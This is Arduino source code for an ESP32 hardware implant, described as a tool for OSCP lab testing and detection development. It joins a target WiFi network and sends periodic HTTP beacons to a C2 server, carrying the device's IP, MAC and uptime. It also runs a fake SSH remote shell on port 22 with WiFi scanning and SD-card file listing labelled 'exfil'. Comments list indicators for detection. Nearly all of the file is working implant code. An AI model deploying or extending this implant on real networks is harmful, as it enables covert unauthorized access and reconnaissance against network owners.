/*
 * ESP32 Lab Implant v1.1
 * For educational lab testing and detection development
 * OSCP+ Lab Environment
 *
 * FEATURES:
 * - STA Mode: Connect to existing WiFi + C2 beaconing
 * - AP Mode: Create own WiFi AP (192.168.4.1) + SSH shell
 *
 * IOCs DOCUMENTED FOR DETECTION:
 * - MAC Address: Unique identifier
 * - Device Type: ESP32 (visible in DHCP/ARP)
 * - Beaconing: Regular HTTP callbacks at intervals
 * - AP Mode SSID: "ESP32_IMPLANT" visible in probe requests
 * - SSH: Port 22 connections from unusual device
 */

#include <WiFi.h>
#include <HTTPClient.h>
#include <SD.h>
#include <SPI.h>
#include <EEPROM.h>
#include <ArduinoJson.h>

// ============== CONFIGURATION ==============
// CHANGE THESE FOR OPERATIONAL SECURITY

// Network Config - STA Mode
const char* sta_ssid = "y2k";               // Target WiFi SSID
const char* sta_password = "12345678";    // WiFi Password

// AP Mode Config
const char* ap_ssid = "ESP32_IMPLANT";      // AP SSID (IOC: visible in probe requests)
const char* ap_password = " implant123";    // AP Password (min 8 chars)
const char* ap_ip = "192.168.4.1";          // AP IP address

// C2 Server Config
const char* c2Domain = "10.13.103.147";     // Your PC's IP
const int c2Port = 8080;

// Implant Config
const char* implantId = "IMPLANT_001";
const long BEACON_INTERVAL = 30000;          // 30 seconds beacon
bool apModeEnabled = true;                  // Start in AP mode (for SSH access)

// ============== GLOBAL VARIABLES ==============
WiFiServer *sshServer = NULL;
WiFiServer *telnetServer = NULL;
String commandBuffer = "";
unsigned long lastBeacon = 0;
bool sdCardPresent = false;

// ============== SETUP ==============
void setup() {
    Serial.begin(115200);
    delay(1000);

    Serial.println("\n========================================");
    Serial.println("ESP32 Lab Implant v1.1 - BOOT");
    Serial.println("========================================");

    // Initialize SD Card
    initSDCard();

    // Initialize EEPROM for config
    EEPROM.begin(512);

    // Choose mode based on config
    if (apModeEnabled) {
        startAPMode();
    } else {
        startSTAMode();
    }

    // Start SSH-like server
    startSSHServer();

    Serial.println("Implant ready!");
    Serial.println("========================================\n");
}

void loop() {
    unsigned long currentTime = millis();

    // Handle SSH connections
    handleSSHClients();

    // STA mode: C2 beaconing
    if (WiFi.status() == WL_CONNECTED && !apModeEnabled) {
        if (currentTime - lastBeacon > BEACON_INTERVAL) {
            sendBeacon("ALIVE");
            lastBeacon = currentTime;
        }
    }

    // Check for serial commands (for testing)
    if (Serial.available()) {
        String cmd = Serial.readString();
        processSerialCommand(cmd);
    }

    delay(10);
}

// ============== WIFI MODES ==============

void startAPMode() {
    Serial.println("Starting AP Mode...");

    // Create WiFi Access Point
    WiFi.mode(WIFI_AP);
    WiFi.softAP(ap_ssid, ap_password);

    delay(500);

    IPAddress IP = WiFi.softAPIP();
    Serial.print("AP IP address: ");
    Serial.println(IP);
    Serial.print("AP SSID: ");
    Serial.println(ap_ssid);
    Serial.print("Connect via: ssh root@192.168.4.1");

    // IOC: AP SSID visible in WiFi probe requests
    Serial.println("\n[IOC] AP Mode SSID '" + String(ap_ssid) + "' is visible!");
    Serial.println("[IOC] Connect with: ssh -o StrictHostKeyChecking=no root@192.168.4.1");
}

void startSTAMode() {
    Serial.println("Starting STA Mode...");

    WiFi.mode(WIFI_STA);
    WiFi.begin(sta_ssid, sta_password);

    int attempts = 0;
    while (WiFi.status() != WL_CONNECTED && attempts < 30) {
        delay(500);
        Serial.print(".");
        attempts++;
    }

    if (WiFi.status() == WL_CONNECTED) {
        Serial.println("\nWiFi Connected!");
        Serial.print("IP: ");
        Serial.println(WiFi.localIP());
        Serial.print("MAC: ");
        Serial.println(WiFi.macAddress());
    } else {
        Serial.println("\nWiFi Connection Failed!");
    }
}

// ============== SSH SERVER ==============

/*
 * Simple SSH-like server
 * Listens on port 22, accepts connections, executes commands
 * IOC: Unusual SSH from ESP32 MAC address
 */
void startSSHServer() {
    sshServer = new WiFiServer(22);
    sshServer->begin();
    Serial.println("\n[SSH Server] Listening on port 22");
    Serial.println("[IOC] SSH connection from ESP32 MAC visible in logs");
}

void handleSSHClients() {
    if (!sshServer) return;

    WiFiClient client = sshServer->available();
    if (client) {
        Serial.println("[SSH] Client connected from: " + client.remoteIP().toString());

        // Send SSH banner
        client.println("SSH-2.0-ESP32SSH_1.0");
        client.println("ESP32 Lab Implant v1.1");
        client.println("Type 'help' for commands");
        client.println();

        // Simple shell
        while (client.connected()) {
            client.print("esp32> ");
            String cmd = client.readStringUntil('\n');
            cmd.trim();

            if (cmd.length() > 0) {
                executeShellCommand(cmd, client);
            }

            delay(10);
        }

        client.stop();
        Serial.println("[SSH] Client disconnected");
    }
}

void executeShellCommand(String cmd, WiFiClient &client) {
    cmd.toLowerCase();

    if (cmd == "help") {
        client.println("Available commands:");
        client.println("  help     - Show this help");
        client.println("  info     - System information");
        client.println("  ip       - Show IP addresses");
        client.println("  mac      - Show MAC address");
        client.println("  scan     - Scan WiFi networks");
        client.println("  exfil    - List SD card files");
        client.println("  beacon   - Send C2 beacon");
        client.println("  status   - Show implant status");
        client.println("  mode     - Switch STA/AP mode");
        client.println("  exit     - Close connection");
    }
    else if (cmd == "info") {
        client.println("=== System Info ===");
        client.print("Uptime: ");
        client.print(millis() / 1000);
        client.println(" seconds");
        client.print("Free Heap: ");
        client.print(ESP.getFreeHeap());
        client.println(" bytes");
        client.print("Chip Model: ");
        client.println(ESP.getChipModel());
        client.print("Chip Cores: ");
        client.println(ESP.getChipCores());
    }
    else if (cmd == "ip") {
        client.println("=== IP Addresses ===");
        if (WiFi.status() == WL_CONNECTED) {
            client.print("STA IP: ");
            client.println(WiFi.localIP());
            client.print("STA Gateway: ");
            client.println(WiFi.gatewayIP());
        }
        client.print("AP IP: ");
        client.println(WiFi.softAPIP());
    }
    else if (cmd == "mac") {
        client.print("MAC: ");
        client.println(WiFi.macAddress());
    }
    else if (cmd == "scan") {
        client.println("=== WiFi Scan ===");
        int n = WiFi.scanNetworks();
        client.print("Networks found: ");
        client.println(n);
        for (int i = 0; i < n; i++) {
            client.print(i + 1);
            client.print(": ");
            client.print(WiFi.SSID(i));
            client.print(" (");
            client.print(WiFi.RSSI(i));
            client.println(" dBm)");
        }
    }
    else if (cmd == "exfil") {
        client.println("=== SD Card Files ===");
        if (sdCardPresent) {
            listFiles("/", client);
        } else {
            client.println("SD Card not present");
        }
    }
    else if (cmd == "beacon") {
        client.println("Sending beacon...");
        sendBeacon("SSH_COMMAND");
        client.println("Beacon sent!");
    }
    else if (cmd == "status") {
        client.println("=== Implant Status ===");
        client.print("Mode: ");
        client.println(apModeEnabled ? "AP" : "STA");
        client.print("Implant ID: ");
        client.println(implantId);
        client.print("Uptime: ");
        client.print(millis() / 1000);
        client.println("s");
        client.print("Free Heap: ");
        client.print(ESP.getFreeHeap());
        client.println(" bytes");
        client.print("SD Card: ");
        client.println(sdCardPresent ? "Present" : "Not found");
    }
    else if (cmd == "mode") {
        client.println("Switching mode not implemented in v1.1");
        client.println("Reboot to switch mode manually");
    }
    else if (cmd == "exit") {
        client.println("Goodbye!");
        client.stop();
    }
    else {
        client.println("Unknown command. Type 'help' for available commands.");
    }

    client.println();
}

// ============== SD CARD ==============
void initSDCard() {
    Serial.println("Initializing SD Card...");

    if (!SD.begin()) {
        Serial.println("SD Card Init FAILED!");
        sdCardPresent = false;
        return;
    }

    Serial.println("SD Card OK!");
    sdCardPresent = true;
}

void listFiles(const char* dirname, WiFiClient &client) {
    File root = SD.open(dirname);
    if (!root) {
        client.println("Failed to open directory");
        return;
    }

    if (!root.isDirectory()) {
        client.println("Not a directory");
        return;
    }

    File file = root.openNextFile();
    while (file) {
        if (file.isDirectory()) {
            client.print("[DIR] ");
            client.println(file.name());
        } else {
            client.print("[FILE] ");
            client.print(file.name());
            client.print(" (");
            client.print(file.size());
            client.println(" bytes)");
        }
        file = root.openNextFile();
    }
    root.close();
}

// ============== C2 BEACONING (STA Mode) ==============
void sendBeacon(const char* status) {
    if (WiFi.status() != WL_CONNECTED) {
        return;
    }

    HTTPClient http;
    String url = "http://" + String(c2Domain) + ":" + String(c2Port) + "/beacon";

    http.begin(url);
    http.addHeader("Content-Type", "application/json");
    http.addHeader("User-Agent", "ESP32HTTPClient/1.0");

    StaticJsonDocument<512> doc;
    doc["id"] = implantId;
    doc["status"] = status;
    doc["ip"] = WiFi.localIP().toString();
    doc["mac"] = WiFi.macAddress();
    doc["uptime"] = millis();
    doc["rssi"] = WiFi.RSSI();
    doc["free_heap"] = ESP.getFreeHeap();

    String jsonPayload;
    serializeJson(doc, jsonPayload);

    int httpCode = http.POST(jsonPayload);

    if (httpCode > 0) {
        Serial.println("Beacon sent! Response: " + String(httpCode));
    }

    http.end();
}

// ============== SERIAL COMMANDS ==============
void processSerialCommand(String cmd) {
    cmd.trim();
    cmd.toLowerCase();

    if (cmd == "scan") {
        Serial.println("Scanning WiFi networks...");
        int n = WiFi.scanNetworks();
        Serial.print("Found ");
        Serial.print(n);
        Serial.println(" networks");
        for (int i = 0; i < n; i++) {
            Serial.print(i + 1);
            Serial.print(": ");
            Serial.print(WiFi.SSID(i));
            Serial.print(" (");
            Serial.print(WiFi.RSSI(i));
            Serial.println(" dBm)");
        }
    }
    else if (cmd == "ip") {
        Serial.print("AP IP: ");
        Serial.println(WiFi.softAPIP());
        Serial.print("STA IP: ");
        Serial.println(WiFi.localIP());
    }
    else if (cmd == "mac") {
        Serial.print("MAC: ");
        Serial.println(WiFi.macAddress());
    }
    else if (cmd == "mode") {
        apModeEnabled = !apModeEnabled;
        Serial.print("Mode switched to: ");
        Serial.println(apModeEnabled ? "AP" : "STA");
    }
    else if (cmd == "beacon") {
        sendBeacon("SERIAL_COMMAND");
    }
    else if (cmd == "help") {
        Serial.println("Available serial commands:");
        Serial.println("  scan   - Scan WiFi networks");
        Serial.println("  ip     - Show IP addresses");
        Serial.println("  mac    - Show MAC address");
        Serial.println("  mode   - Switch AP/STA mode");
        Serial.println("  beacon - Send C2 beacon");
    }
    else {
        Serial.println("Unknown command. Type 'help'.");
    }
}

// ============== IOCs SUMMARY ==============
/*
 * DETECTION IOCs:
 *
 * AP MODE:
 * - WiFi probe request with SSID "ESP32_IMPLANT"
 * - ARP entry: 192.168.4.1 -> 24:0A:C4:xx:xx:xx
 * - SSH connection to unusual device
 *
 * STA MODE:
 * - Regular HTTP POST every 30s (BEACON_INTERVAL)
 * - User-Agent: "ESP32HTTPClient/1.0"
 * - MAC prefix 24:0A:C4
 *
 * SSH:
 * - Port 22 connection from ESP32 device
 * - SSH banner "SSH-2.0-ESP32SSH_1.0"
 */